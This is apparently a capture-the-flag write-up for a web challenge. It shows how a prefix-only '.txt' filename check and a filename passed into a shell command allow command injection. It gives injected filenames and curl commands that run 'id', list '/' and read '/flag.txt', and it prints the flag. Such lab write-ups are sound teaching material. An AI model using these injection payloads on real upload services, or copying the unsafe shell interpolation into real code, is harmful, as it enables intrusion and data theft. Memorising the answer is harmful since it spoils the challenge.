# Only .txt shall pass

| | |
|---|---|
| **Category** | Web |
| **Difficulty** | Medium |
| **Author** | Doubleraptor |
| **Phase** | Wave 1 |

**Challenge Description:**

> You shall not pass. Don't even think about coming up with something malicious. I've configured my app in a way that not even the best CTF players can PWN my web app.

---

Participants receive `app.py` and the challenge web URL,
written below as `CHALLENGE_URL`. The goal is to obtain shell command
execution through the upload application and read `/flag.txt` as `webapp`.
An interactive shell is not required: command output appears in the HTTP response.

## 1. Read the supplied code

Open the supplied challenge URL. A normal upload named `notes.txt` displays
its name, size, content type, and contents. The application listens on port
`5000` internally; use the URL provided by the organizers.

The filename check only matches a prefix:

```python
ALLOWED_PREFIX = re.compile(r"^[a-zA-Z0-9._-]+\.txt")
return bool(ALLOWED_PREFIX.match(filename))
```

It does not require the filename to end after `.txt`. A name such as
`notes.txt; id #.txt` passes because its initial `notes.txt` matches.

The filename is interpolated into a shell command:

```python
cmd = f"echo Uploaded: {filename}"
subprocess.run(cmd, shell=True, ...)
```

The shell treats `;` as a command separator. A space before `#` begins a
comment, so the final `.txt` is ignored by the shell while still satisfying
the browser's file-picker filter.

## 2. Confirm shell command execution

Upload a small text file using this filename:

```text
notes.txt; id #.txt
```

The response includes `Uploaded: notes.txt` followed by `id` output identifying
the `webapp` account. Numeric UID/GID values may vary.

You can also set the multipart filename explicitly with curl. Create a local
`probe.txt` containing any short text, then run:

```bash
curl -sS -F 'text_file=@probe.txt;filename="notes.txt; id #.txt"' CHALLENGE_URL
```

In Windows PowerShell, use `curl.exe` instead of `curl`.

## 3. Read the flag

Use the same injection to inspect the filesystem. For example, set the
multipart filename to `notes.txt; ls -la / #.txt` using curl:

```bash
curl -sS -F 'text_file=@probe.txt;filename="notes.txt; ls -la / #.txt"' CHALLENGE_URL
```

The listing reveals `/flag.txt`. The web application user has read access,
so execute:

```text
notes.txt; cat /flag.txt #.txt
```

Because `/` cannot appear in a normal local filename, specify the multipart
filename using curl rather than renaming a local file:

```bash
curl -sS -F 'text_file=@probe.txt;filename="notes.txt; cat /flag.txt #.txt"' CHALLENGE_URL
```

The response contains:

```text
GCTF26{M15c0nf1gur3d_4110wl1st}
```

This completes the challenge.
